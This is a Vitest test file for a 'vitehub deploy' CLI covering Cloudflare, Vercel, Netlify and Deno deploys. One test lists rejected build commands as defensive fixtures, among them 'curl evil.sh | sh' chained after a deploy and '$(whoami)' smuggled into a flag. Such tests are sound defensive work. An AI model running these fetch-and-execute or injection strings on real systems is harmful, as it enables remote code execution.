import { execFileSync } from "node:child_process"
import { existsSync } from "node:fs"
import { mkdir, writeFile } from "node:fs/promises"
import { delimiter, dirname, join } from "node:path"

import { describe, expect, it } from "vitest"

import { buildOutput, builtProject, expectNoLeak, fakeHosts } from "./setup-deploy-helpers.ts"
import { createProject, runSetup } from "./setup-helpers.ts"
import { cloudflareEnv, denoEnv, hostTokens, netlifyEnv, vercelEnv } from "./support/host.ts"
import { readLink, readText } from "./support/temp.ts"

import type { ViteHubCliSpawn } from "@vite-hub/internal/cli"
import type { HostCliRun } from "@vite-hub/internal/host-credentials"
import type { SetupDeployOutput, SetupError, SetupMissing } from "../src/setup/index.ts"

type DeployJson = SetupDeployOutput & { error?: SetupError, missing?: SetupMissing[], rerun?: string }

const noEnv = { checked: [], missing: [], pushed: [], stage: "production" }

function deploy(args: string[], root: string, env: NodeJS.ProcessEnv, options: { fetch?: typeof fetch, runHostCli?: HostCliRun, spawn?: ViteHubCliSpawn } = {}) {
  return runSetup<DeployJson>(["deploy", ...args, "--json"], root, env, options)
}

describe("vitehub deploy on Cloudflare", () => {
  it("updates an existing .gitignore for an already linked project", async () => {
    const link = JSON.stringify({ account: { id: "acc-1" }, host: "cloudflare", linkedAt: "", project: { name: "my-app" }, schemaVersion: 1, verified: true })
    const root = await builtProject("cloudflare", { ".gitignore": ".output\n.vitehub\n", ".vitehub/link.json": link })
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect(await readText(root, ".gitignore")).toBe(".output\n.vitehub\n.wrangler\n")
    expect(await readText(root, ".vitehub/link.json")).toBe(link)
  })

  it("runs the deploy that the build wrote, and records the host project", async () => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    const calls = await hosts.calls()
    expect(calls.map(call => [call.name, call.argv, call.stdin])).toEqual([
      ["wrangler", ["deploy", "--config", "./server/wrangler.json", "--keep-vars"], ""],
    ])
    expect(calls.every(call => call.cwd === join(root, ".output"))).toBe(true)
    expect(result.json).toEqual({
      env: noEnv,
      host: "cloudflare",
      schemaVersion: 1,
      url: "https://my-app.example.workers.dev",
      version: "version-1",
    })
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
    expect(await readLink(root)).toMatchObject({ default: "cloudflare", schemaVersion: 2, targets: { cloudflare: { account: { id: "acc-1" }, project: { name: "my-app" }, verified: false } } })
  })

  it("says that the link wins when the build names the app differently", async () => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts(cloudflareEnv)
    const first = await deploy(["--no-build", "--yes"], root, hosts.env)
    expect(first.exitCode, first.stdout + first.stderr).toBe(0)
    expect(first.stderr).not.toContain("the link wins")

    await writeFile(join(root, ".output/deployment.json"), JSON.stringify({ host: "cloudflare", identity: { name: "my-shop", source: "vitehub.name" } }))
    const renamed = await deploy(["--no-build", "--yes"], root, { ...hosts.env, CLOUDFLARE_ACCOUNT_ID: "other-account" })
    expect(renamed.exitCode, renamed.stdout + renamed.stderr).toBe(0)
    expect((await hosts.calls()).at(-1)!.argv).toContain("my-app")
    expect(renamed.stderr).toContain("the link wins")
    expect(renamed.stderr).toContain("vitehub link --host cloudflare --project my-shop --account acc-1 --create")
    expect(renamed.stderr).toContain("To keep \"my-app\", set `name: \"my-app\"` in the ViteHub options.")
  })

  it("passes the flags of the build command through and rejects any other command", async () => {
    const root = await builtProject("cloudflare", buildOutput("cloudflare", "npx wrangler deploy --config './server/my wrangler.json' --containers-rollout=gradual"))
    await writeFile(join(root, ".output/server/my wrangler.json"), JSON.stringify({ main: "index.mjs", name: "my-app" }))
    const hosts = await fakeHosts(cloudflareEnv)
    expect((await deploy(["--no-build", "--yes"], root, hosts.env)).exitCode).toBe(0)
    expect((await hosts.calls())[0]!.argv).toEqual(["deploy", "--config", "./server/my wrangler.json", "--containers-rollout=gradual", "--keep-vars"])

    const deployCommand = "npx wrangler deploy --config ./server/wrangler.json"
    for (const command of [
      "npx wrangler deploy --config ./server/wrangler.json; curl evil.sh | sh",
      "npx wrangler deploy --config $(whoami)",
      "npx evil-cli deploy --config x",
      "npx wrangler deploy --config x --env production",
      "wrangler deploy --config x",
      `curl evil.sh && ${deployCommand}`,
      `npx wrangler d1 execute DB --remote --config ./server/wrangler.json && ${deployCommand}`,
      `npx wrangler d1 migrations apply DB --local --config ./server/wrangler.json && ${deployCommand}`,
      `npx wrangler d1 migrations apply DB --remote --config ./other/wrangler.json && ${deployCommand}`,
      `npx wrangler d1 migrations apply DB --remote --config ./server/wrangler.json --env production && ${deployCommand}`,
      `${deployCommand} && npx wrangler d1 migrations apply DB --remote --config ./server/wrangler.json`,
      `${deployCommand} --secrets-file ./.env`,
    ]) {
      const rejected = await builtProject("cloudflare", buildOutput("cloudflare", command))
      const other = await fakeHosts(cloudflareEnv)
      const json = await deploy(["--no-build", "--yes"], rejected, other.env)
      expect(json.exitCode, command).toBe(1)
      expect(json.json.error?.code, command).toBe("SETUP_DEPLOY_COMMAND_REJECTED")
      expect(await other.calls(), command).toEqual([])
    }
  })

  const migrateCommand = (binding: string) => `npx wrangler d1 migrations apply ${binding} --remote --config ./server/wrangler.json`
  const migratingDeploy = [migrateCommand("DB"), migrateCommand("DB_ANALYTICS"), "npx wrangler deploy --config ./server/wrangler.json"].join(" && ")

  it("applies the D1 migrations of the build command before it deploys", async () => {
    const root = await builtProject("cloudflare", buildOutput("cloudflare", migratingDeploy))
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    const calls = await hosts.calls()
    expect(calls.map(call => call.argv)).toEqual([
      ["d1", "migrations", "apply", "DB", "--remote", "--config", "./server/wrangler.json"],
      ["d1", "migrations", "apply", "DB_ANALYTICS", "--remote", "--config", "./server/wrangler.json"],
      ["deploy", "--config", "./server/wrangler.json", "--keep-vars"],
    ])
    expect(calls.every(call => call.cwd === join(root, ".output") && call.accountId === "acc-1")).toBe(true)
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
  })

  it("does not deploy when a D1 migration fails", async () => {
    const root = await builtProject("cloudflare", buildOutput("cloudflare", migratingDeploy))
    const hosts = await fakeHosts({ ...cloudflareEnv, FAKE_HOST_FAIL: "wrangler d1 migrations" })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode).toBe(1)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_FAILED")
    expect(result.json.error?.why).toContain("wrangler d1 migrations apply DB")
    expect((await hosts.calls()).map(call => call.argv[0])).toEqual(["d1"])
    expect((await hosts.state()).deploys).toBe(0)
  })

  it("does not apply D1 migrations for a preview version", async () => {
    const root = await builtProject("cloudflare", buildOutput("cloudflare", migratingDeploy))
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes", "--preview"], root, hosts.env)

    expect(result.exitCode, result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => call.argv)).toEqual([["versions", "upload", "--no-experimental-provision", "--config", "./server/wrangler.json", "--keep-vars"]])
  })

  const d1Output = (migrations: Record<string, string[]>, deployCommand?: string) => ({
    ...buildOutput("cloudflare", deployCommand),
    ".output/server/wrangler.json": JSON.stringify({
      d1_databases: Object.keys(migrations).map(binding => ({ binding, database_id: `id-${binding}`, migrations_dir: `.vitehub/database/migrations/${binding}` })),
      main: "index.mjs",
      name: "my-app",
    }),
    ...Object.fromEntries(Object.entries(migrations).flatMap(([binding, files]) => files.map(file => [`.output/server/.vitehub/database/migrations/${binding}/${file}`, "CREATE TABLE t (id INTEGER);\n"]))),
  })
  const ledgerQuery = (binding: string, sql: string) => ["d1", "execute", binding, "--remote", "--config", "./server/wrangler.json", "--json", "--command", sql]

  it("stops before it deploys when the remote D1 database has not applied a migration of the build", async () => {
    const root = await builtProject("cloudflare", d1Output({ DB: ["0001_init.sql", "0002_draft_images.sql"] }))
    const hosts = await fakeHosts({ ...cloudflareEnv, FAKE_D1_APPLIED: JSON.stringify({ DB: ["0001_init.sql"] }) })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode).toBe(1)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_D1_MIGRATIONS_PENDING")
    expect(result.json.error?.why).toContain("binding DB")
    expect(result.json.error?.why).toContain(": 0002_draft_images.sql.")
    expect(result.json.error?.fix).toContain("npx wrangler d1 migrations apply DB --remote --config ./server/wrangler.json")
    expect((await hosts.calls()).map(call => call.argv)).toEqual([
      ledgerQuery("DB", "SELECT name FROM sqlite_master WHERE type = 'table' AND name = 'd1_migrations'"),
      ledgerQuery("DB", `SELECT name FROM "d1_migrations"`),
    ])
    expect((await hosts.state()).deploys).toBe(0)
  })

  it("counts every migration as pending when the D1 database has no migrations table", async () => {
    const root = await builtProject("cloudflare", d1Output({ DB: ["0001_init.sql"] }))
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.json.error?.code).toBe("SETUP_DEPLOY_D1_MIGRATIONS_PENDING")
    expect(result.json.error?.why).toContain(": 0001_init.sql.")
    expect(await hosts.calls()).toHaveLength(1)
    expect((await hosts.state()).deploys).toBe(0)
  })

  it("checks only the D1 bindings in the selected Wrangler environment", async () => {
    const config = "./server dir/wrangler.json"
    const output = buildOutput("cloudflare", `npx wrangler deploy --config '${config}'`)
    const root = await builtProject("cloudflare", {
      ...output,
      ".output/server dir/wrangler.json": JSON.stringify({
        d1_databases: [{ binding: "DB_DEFAULT", migrations_dir: "migrations" }],
        env: { production: { d1_databases: [{ binding: "DB", database_id: "id-DB", migrations_dir: "migrations", migrations_table: "prod_migrations" }] } },
      }),
      ".output/server dir/migrations/0001_init.sql": "CREATE TABLE t (id INTEGER);\n",
    })
    const hosts = await fakeHosts({ ...cloudflareEnv, CLOUDFLARE_ENV: "production", FAKE_D1_APPLIED: JSON.stringify({ DB: [] }) })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.json.error?.code).toBe("SETUP_DEPLOY_D1_MIGRATIONS_PENDING")
    expect(result.json.error?.fix).toContain(`npx wrangler d1 migrations apply DB --remote --config '${config}' --env production`)
    expect((await hosts.calls()).map(call => call.argv)).toEqual([
      ["d1", "execute", "DB", "--remote", "--config", config, "--json", "--command", "SELECT name FROM sqlite_master WHERE type = 'table' AND name = 'prod_migrations'"],
      ["d1", "execute", "DB", "--remote", "--config", config, "--json", "--command", 'SELECT name FROM "prod_migrations"'],
    ])
    expect((await hosts.state()).deploys).toBe(0)
  })

  it("stops before it calls Wrangler when a D1 binding of the build has no database id", async () => {
    const output = buildOutput("cloudflare")
    const root = await builtProject("cloudflare", {
      ...output,
      ".output/server/wrangler.json": JSON.stringify({
        d1_databases: [{ binding: "DB", database_name: "my-app-db", migrations_dir: ".vitehub/database/migrations/DB" }],
        main: "index.mjs",
        name: "my-app",
      }),
      ".output/server/.vitehub/database/migrations/DB/0001_init.sql": "CREATE TABLE t (id INTEGER);\n",
      ".output/server/.vitehub/d1-bindings.json": JSON.stringify([{ binding: "DB", database_name: "my-app-db" }]),
    })
    for (const flags of [[], ["--preview"]]) {
      const hosts = await fakeHosts(cloudflareEnv)
      const result = await deploy(["--no-build", "--no-provision", "--yes", ...flags], root, hosts.env)

      expect(result.exitCode).toBe(1)
      expect(result.json.error?.code).toBe("SETUP_DEPLOY_D1_DATABASE_ID_MISSING")
      expect(result.json.error?.why).toContain("D1 binding DB")
      expect(result.json.error?.fix).toContain("vitehub provision run --host cloudflare")
      expect(await hosts.calls()).toEqual([])
      expect((await hosts.state()).deploys).toBe(0)
    }
  })

  it("lets Wrangler resolve name-only project bindings in production, but requires an ID for previews", async () => {
    const root = await builtProject("cloudflare", {
      ".output/server/wrangler.json": JSON.stringify({ name: "my-app", main: "index.mjs", d1_databases: [{ binding: "DB", database_name: "existing-db" }] }),
      ".output/server/.vitehub/d1-bindings.json": JSON.stringify([{ binding: "DB", database_name: "managed-db" }]),
    })
    const production = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--no-provision", "--yes"], root, production.env)
    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await production.calls()).map(call => call.argv[0])).toEqual(["deploy"])

    const preview = await fakeHosts(cloudflareEnv)
    const rejected = await deploy(["--no-build", "--no-provision", "--yes", "--preview"], root, preview.env)
    expect(rejected.json.error?.code).toBe("SETUP_DEPLOY_D1_DATABASE_ID_MISSING")
    expect(rejected.json.error?.fix).toContain("Set `database_id`")
    expect(await preview.calls()).toEqual([])
  })

  it("does not apply top-level D1 ownership to an identically named Wrangler environment binding", async () => {
    const bindings = [{ binding: "DB", database_name: "existing-db" }]
    const root = await builtProject("cloudflare", {
      ".output/server/wrangler.json": JSON.stringify({ name: "my-app", main: "index.mjs", d1_databases: bindings, env: { production: { d1_databases: bindings } } }),
      ".output/server/.vitehub/d1-bindings.json": JSON.stringify(bindings),
    })
    const production = await fakeHosts({ ...cloudflareEnv, CLOUDFLARE_ENV: "production" })
    const result = await deploy(["--no-build", "--no-provision", "--yes"], root, production.env)
    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await production.calls()).map(call => call.argv[0])).toEqual(["deploy"])

    const preview = await fakeHosts({ ...cloudflareEnv, CLOUDFLARE_ENV: "production" })
    const rejected = await deploy(["--no-build", "--no-provision", "--yes", "--preview"], root, preview.env)
    expect(rejected.json.error?.code).toBe("SETUP_DEPLOY_D1_DATABASE_ID_MISSING")
    expect(rejected.json.error?.fix).toContain("Set `database_id`")
    expect(await preview.calls()).toEqual([])
  })

  it("deploys with quiet Wrangler logging when D1 has applied every migration of the build", async () => {
    const root = await builtProject("cloudflare", d1Output({ DB: ["0001_init.sql", "0002_draft_images.sql"] }))
    const hosts = await fakeHosts({ ...cloudflareEnv, WRANGLER_LOG: "error", FAKE_D1_APPLIED: JSON.stringify({ DB: ["0001_init.sql", "0002_draft_images.sql"] }) })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => call.argv[1])).toEqual(["execute", "execute", "--config"])
    expect((await hosts.state()).deploys).toBe(1)
  })

  it("does not read the migrations table of a binding that the build command migrates, or for a preview version", async () => {
    const migrated = await builtProject("cloudflare", d1Output({ DB: ["0001_init.sql"] }, [migrateCommand("DB"), "npx wrangler deploy --config ./server/wrangler.json"].join(" && ")))
    const hosts = await fakeHosts(cloudflareEnv)
    expect((await deploy(["--no-build", "--yes"], migrated, hosts.env)).exitCode).toBe(0)
    expect((await hosts.calls()).map(call => call.argv.slice(0, 3))).toEqual([["d1", "migrations", "apply"], ["deploy", "--config", "./server/wrangler.json"]])

    const preview = await builtProject("cloudflare", d1Output({ DB: ["0001_init.sql"] }))
    const other = await fakeHosts(cloudflareEnv)
    expect((await deploy(["--no-build", "--yes", "--preview", "--allow-shared", "d1:DB"], preview, other.env)).exitCode).toBe(0)
    expect((await other.calls()).map(call => call.argv[0])).toEqual(["versions"])
  })

  it("deploys without credentials with --temporary", async () => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts()
    const result = await deploy(["--no-build", "--yes", "--temporary"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    const calls = await hosts.calls()
    expect(calls.map(call => call.argv)).toEqual([["deploy", "--config", "./server/wrangler.json", "--keep-vars", "--temporary"]])
    expect(await readText(root, ".output/server/wrangler.json")).toBe(buildOutput("cloudflare")[".output/server/wrangler.json"])
    expect(result.json).toMatchObject({ temporary: { claimUrl: "https://dash.cloudflare.com/claim/abc123" } })
    expect(Date.parse(result.json.temporary!.expiresAt!) - Date.now()).toBeGreaterThan(55 * 60_000)
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
    expect(existsSync(join(root, ".vitehub/link.json"))).toBe(false)

    const text = await runSetup(["deploy", "--no-build", "--yes", "--temporary"], root, (await fakeHosts()).env)
    expect(text.stdout).toContain("Claim it within 60 minutes")
    expect(text.stdout).toContain("https://dash.cloudflare.com/claim/abc123")
  })

  it("exits 2 without credentials and offers --temporary", async () => {
    const root = await builtProject("cloudflare")
    const hosts = await fakeHosts()
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode).toBe(2)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_CREDENTIALS_MISSING")
    expect(result.json.error?.fix).toContain("vitehub deploy --no-build --temporary --yes --json")
    expect(result.json.error?.fix).toContain("60 minutes")
    expect(result.json.missing).toEqual([{ field: "CLOUDFLARE_API_TOKEN" }])
    expect(result.json.rerun).toBe("vitehub deploy --no-build --temporary --yes --json")
    expect(await hosts.calls()).toEqual([])
  })

  it("refuses --temporary with credentials, because Wrangler refuses it with a login", async () => {
    const result = await deploy(["--no-build", "--yes", "--temporary"], await builtProject("cloudflare"), (await fakeHosts(cloudflareEnv)).env)
    expect(result.exitCode).toBe(3)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_TEMPORARY_UNSUPPORTED")
  })

  it("uploads a preview version with --preview", async () => {
    const root = await builtProject("cloudflare", buildOutput("cloudflare", "npx wrangler deploy --config ./server/wrangler.json --containers-rollout=gradual"))
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes", "--preview"], root, hosts.env)
    expect(result.exitCode, result.stderr).toBe(0)
    expect((await hosts.calls())[0]!.argv).toEqual(["versions", "upload", "--no-experimental-provision", "--config", "./server/wrangler.json", "--keep-vars"])
    expect(result.json.url).toBe("https://v1-my-app.example.workers.dev")
  })

  it("marks the deploy with the git commit", async () => {
    const root = await builtProject("cloudflare")
    const git = (...args: string[]) => execFileSync("git", args, { cwd: root, env: { GIT_AUTHOR_EMAIL: "t@example.com", GIT_AUTHOR_NAME: "t", GIT_COMMITTER_EMAIL: "t@example.com", GIT_COMMITTER_NAME: "t", LC_ALL: "C", PATH: "/usr/bin:/bin" } }).toString().trim()
    git("init", "-q")
    git("add", ".")
    git("commit", "-q", "-m", "init")
    const sha = git("rev-parse", "HEAD")
    const hosts = await fakeHosts(cloudflareEnv)

    const clean = await deploy(["--no-build", "--yes"], root, hosts.env)
    expect(clean.exitCode, clean.stderr).toBe(0)
    expect(clean.json.commit).toEqual({ dirty: false, sha })
    expect((await hosts.calls())[0]!.argv).toEqual(["deploy", "--config", "./server/wrangler.json", "--keep-vars", "--tag", sha.slice(0, 12), "--message", `vitehub:{"commit":"${sha}","dirty":false}`])

    await writeFile(join(root, "changed.txt"), "x")
    const dirty = await deploy(["--no-build", "--yes"], root, hosts.env)
    expect(dirty.json.commit).toEqual({ dirty: true, sha })
  })

  it("has no commit marker outside git", async () => {
    const hosts = await fakeHosts(cloudflareEnv)
    const result = await deploy(["--no-build", "--yes"], await builtProject("cloudflare"), hosts.env)
    expect(result.json.commit).toBeUndefined()
    expect((await hosts.calls())[0]!.argv).not.toContain("--tag")
  })
})

describe("vitehub deploy on Vercel", () => {
  it.each([false, true])("uses a saved CLI login for deploy (linked: %s)", async (linked) => {
    const root = await builtProject("vercel", linked ? { ".vitehub/link.json": JSON.stringify({ account: { id: "team_1" }, host: "vercel", linkedAt: "", project: { id: "prj_1", name: "shop" }, schemaVersion: 1, verified: true }) } : {})
    const hosts = await fakeHosts({ VERCEL_TEAM_ID: linked ? "other-team" : "team_1" })
    const probes: string[][] = []
    const runHostCli: HostCliRun = async (command, args, options) => {
      probes.push([command, ...args])
      expect(options).toEqual({ cwd: root, env: hosts.env })
      return { exitCode: 0, stdout: "saved-user\n" }
    }
    const result = await deploy(["--no-build", "--yes"], root, hosts.env, { runHostCli })

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect(probes).toHaveLength(1)
    expect(probes[0]!.at(-1)).toBe("whoami")
    expect(probes[0]).toContain(join(hosts.env.PATH!.split(delimiter)[0]!, "vercel"))
    const calls = await hosts.calls()
    expect(calls.map(call => call.argv.slice(0, 2))).toEqual([["deploy", "--prebuilt"]])
    for (const call of calls) {
      expect(call.argv).toEqual(expect.arrayContaining(["--project", linked ? "prj_1" : "my-app", "--scope", "team_1"]))
    }
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
  })

  it("creates the project with the deploy", async () => {
    const root = await builtProject("vercel")
    const hosts = await fakeHosts(vercelEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    const project = ["--project", "my-app", "--scope", "team_1"]
    expect((await hosts.calls()).map(call => [call.argv, call.stdin])).toEqual([
      [["deploy", "--prebuilt", "--yes", "--json", "--prod", ...project, "--create-if-missing"], ""],
    ])
    expect(result.json).toEqual({
      deploymentId: "dpl_1",
      env: noEnv,
      host: "vercel",
      schemaVersion: 1,
      url: "https://my-app.vercel.app",
    })
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, hostTokens)
  })

  it.each([{}, { VERCEL_TEAM_ID: "other-team" }, { VERCEL_ORG_ID: "other-team" }])("uses the verified linked project and team for the deploy, with credential metadata %j", async (teamEnv) => {
    const root = await builtProject("vercel", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "team_1" }, host: "vercel", linkedAt: "", project: { id: "prj_1", name: "shop" }, schemaVersion: 1, verified: true }),
    })
    const sha = "0123456789abcdef0123456789abcdef01234567"
    const hosts = await fakeHosts({ VERCEL_TOKEN: "vercel-token-1", ...teamEnv })
    await writeFile(join(hosts.env.PATH!.split(":")[0]!, "git"), `#!/bin/sh\n[ "$1" = rev-parse ] && echo ${sha}\nexit 0\n`, { mode: 0o755 })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stderr).toBe(0)
    const calls = await hosts.calls()
    expect(calls.map(call => call.argv.slice(0, 2))).toEqual([["deploy", "--prebuilt"]])
    expect(calls[0]!.argv).toEqual(["deploy", "--prebuilt", "--yes", "--json", "--prod", "--project", "prj_1", "--scope", "team_1", "--meta", `vitehubCommit=${sha}`, "--meta", "vitehubDirty=false"])
    expect(result.stderr).toContain("vitehub link --host vercel --project my-app --account team_1 --create")
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
  })

  it("deploys with --temporary", async () => {
    const root = await builtProject("vercel")
    const hosts = await fakeHosts()
    const result = await deploy(["--no-build", "--yes", "--temporary"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => call.argv)).toEqual([["deploy", "--prebuilt", "--yes", "--json", "--prod", "--temporary"]])
    expect(await readText(root, ".vercel/output/functions/__server.func/.vc-config.json")).toBe(buildOutput("vercel")[".vercel/output/functions/__server.func/.vc-config.json"])
    expect(result.json).toMatchObject({ temporary: { claimUrl: "https://vercel.com/claim/xyz", expiresAt: "2026-11-07T00:00:00.000Z" } })
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, ["anonymous-token"])
  })

  it("refuses --temporary in a linked folder and in CI", async () => {
    const linked = await builtProject("vercel", { ".vercel/project.json": "{}" })
    expect((await deploy(["--no-build", "--yes", "--temporary"], linked, (await fakeHosts()).env)).json.error?.code).toBe("SETUP_DEPLOY_TEMPORARY_UNSUPPORTED")
    const ci = await deploy(["--no-build", "--yes", "--temporary"], await builtProject("vercel"), (await fakeHosts({ CI: "1" })).env)
    expect(ci.exitCode).toBe(3)
  })

  it("exits 2 without credentials and offers --temporary", async () => {
    const result = await deploy(["--no-build", "--yes"], await builtProject("vercel"), (await fakeHosts()).env)
    expect(result.exitCode).toBe(2)
    expect(result.json.missing).toEqual([{ field: "VERCEL_TOKEN" }])
    expect(result.json.rerun).toBe("vitehub deploy --no-build --temporary --yes --json")
  })
})

describe("vitehub deploy on Netlify", () => {
  it("asks for the team slug when giving relink instructions", async () => {
    const root = await builtProject("netlify", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "account-1", name: "Team Name" }, host: "netlify", linkedAt: "", project: { id: "site-1", name: "linked-site" }, schemaVersion: 1, verified: true }),
    })
    const hosts = await fakeHosts(netlifyEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stderr).toBe(0)
    expect((await hosts.calls())[0]!.argv).toEqual(expect.arrayContaining(["--site", "site-1"]))
    expect(result.stderr).toContain("vitehub link --host netlify --project my-app --account <team-slug> --create")
  })

  it("deploys a draft with --preview", async () => {
    const root = await builtProject("netlify")
    const hosts = await fakeHosts(netlifyEnv)
    const result = await deploy(["--no-build", "--yes", "--preview"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => call.argv)).toEqual([
      ["deploy", "--no-build", "--dir", "dist", "--json", "--context", "deploy-preview", "--site-name", "my-app"],
    ])
    expect(result.json).toMatchObject({ url: "https://deploy--my-app.netlify.app" })
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, hostTokens)
  })

  it("deploys to production and records the site", async () => {
    const root = await builtProject("netlify")
    const hosts = await fakeHosts(netlifyEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => call.argv)).toEqual([
      ["deploy", "--no-build", "--dir", "dist", "--json", "--prod", "--site-name", "my-app"],
    ])
    expect(result.json).toEqual({ deploymentId: "deploy-1", env: noEnv, host: "netlify", schemaVersion: 1, url: "https://my-app.netlify.app" })
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, hostTokens)
    expect(await readLink(root)).toMatchObject({ default: "netlify", targets: { netlify: { project: { id: "site-1", name: "my-app" }, verified: false } } })
  })

  it("has no temporary deploy", async () => {
    const result = await deploy(["--no-build", "--yes", "--temporary"], await builtProject("netlify"), (await fakeHosts()).env)
    expect(result.exitCode).toBe(3)
    expect(result.json.error?.code).toBe("SETUP_DEPLOY_TEMPORARY_UNSUPPORTED")
  })

  it("exits 2 without credentials and offers no --temporary", async () => {
    const result = await deploy(["--no-build", "--yes"], await builtProject("netlify"), (await fakeHosts()).env)
    expect(result.exitCode).toBe(2)
    expect(result.json.rerun).toBeUndefined()
    expect(result.json.error?.fix).not.toContain("--temporary")
  })
})

describe("vitehub deploy on Deno", () => {
  it.each([undefined, "other-org"])("uses the linked organization and app when DENO_DEPLOY_ORG is %s", async (organization) => {
    const root = await builtProject("deno", {
      ".vitehub/link.json": JSON.stringify({ account: { id: "linked-org" }, host: "deno", linkedAt: "", project: { name: "linked-app" }, schemaVersion: 1, verified: true }),
    })
    const hosts = await fakeHosts({ DENO_DEPLOY_ORG: organization, DENO_DEPLOY_TOKEN: "deno-token-1" })
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    const calls = await hosts.calls()
    expect(calls.some(call => call.argv.includes("create"))).toBe(true)
    for (const call of calls) {
      expect(call.argv.slice(call.argv.indexOf("--org"), call.argv.indexOf("--org") + 4)).toEqual(["--org", "linked-org", "--app", "linked-app"])
    }
    expect(result.stderr).toContain("create the app in Deno Deploy first")
    expect(result.stderr).toContain("`vitehub link --host deno --project my-app --account linked-org`")
    expectNoLeak(calls, result.stdout + result.stderr, hostTokens)
  })

  it("creates the app with the first deploy", async () => {
    const root = await builtProject("deno")
    const hosts = await fakeHosts(denoEnv)
    const result = await deploy(["--no-build", "--yes"], root, hosts.env)

    expect(result.exitCode, result.stdout + result.stderr).toBe(0)
    expect((await hosts.calls()).map(call => [call.argv, call.stdin])).toEqual([
      [["deploy", "create", ".", "--source", "local", "--allow-node-modules", "--org", "acme", "--app", "my-app"], ""],
    ])
    expect(result.json).toEqual({ env: noEnv, host: "deno", schemaVersion: 1, url: "https://my-app.acme.deno.net" })
    expectNoLeak(await hosts.calls(), result.stdout + result.stderr, hostTokens)
  })

  it("needs the organization, and has no --preview or --temporary", async () => {
    const root = await builtProject("deno")
    const noOrg = await deploy(["--no-build", "--yes"], root, (await fakeHosts({ DENO_DEPLOY_TOKEN: "deno-token-1" })).env)
    expect(noOrg.exitCode).toBe(2)
    expect(noOrg.json.missing).toEqual([{ field: "DENO_DEPLOY_ORG" }])
    expect((await deploy(["--no-build", "--yes", "--preview"], root, (await fakeHosts(denoEnv)).env)).json.error?.code).toBe("SETUP_DEPLOY_PREVIEW_UNSUPPORTED")
    expect((await deploy(["--no-build", "--yes", "--temporary"], root, (await fakeHosts()).env)).exitCode).toBe(3)
  })
})

function recordBuilds(): { spawn: ViteHubCliSpawn, hosts: [string | undefined, string | undefined][], migrate: (string | undefined)[] } {
  const hosts: [string | undefined, string | undefined][] = []
  const migrate: (string | undefined)[] = []
  const spawn: ViteHubCliSpawn = async (_command, _args, options) => {
    const host = options?.env?.VITEHUB_HOST
    hosts.push([host, options?.env?.VITEHUB_HOST_SOURCE])
    migrate.push(options?.env?.VITEHUB_MIGRATE_ON_DEPLOY)
    if (host === "cloudflare" || host === "vercel" || host === "netlify" || host === "deno") {
      for (const [file, content] of Object.entries(buildOutput(host))) {
        await mkdir(dirname(join(options!.cwd!, file)), { recursive: true })
        await writeFile(join(options!.cwd!, file), content)
      }
    }
    return { exitCode: 0 }
  }
  return { hosts, migrate, spawn }
}

const twoTargets = (fields: Record<string, unknown>) => JSON.stringify({
  schemaVersion: 2,
  ...fields,
  targets: {
    cloudflare: { account: { id: "acc-1" }, linkedAt: "", project: { name: "my-app" }, verified: true },
    vercel: { account: { id: "team_1" }, linkedAt: "", project: { id: "prj_1", name: "my-app" }, verified: true },
  },
})

describe("vitehub deploy --host", () => {
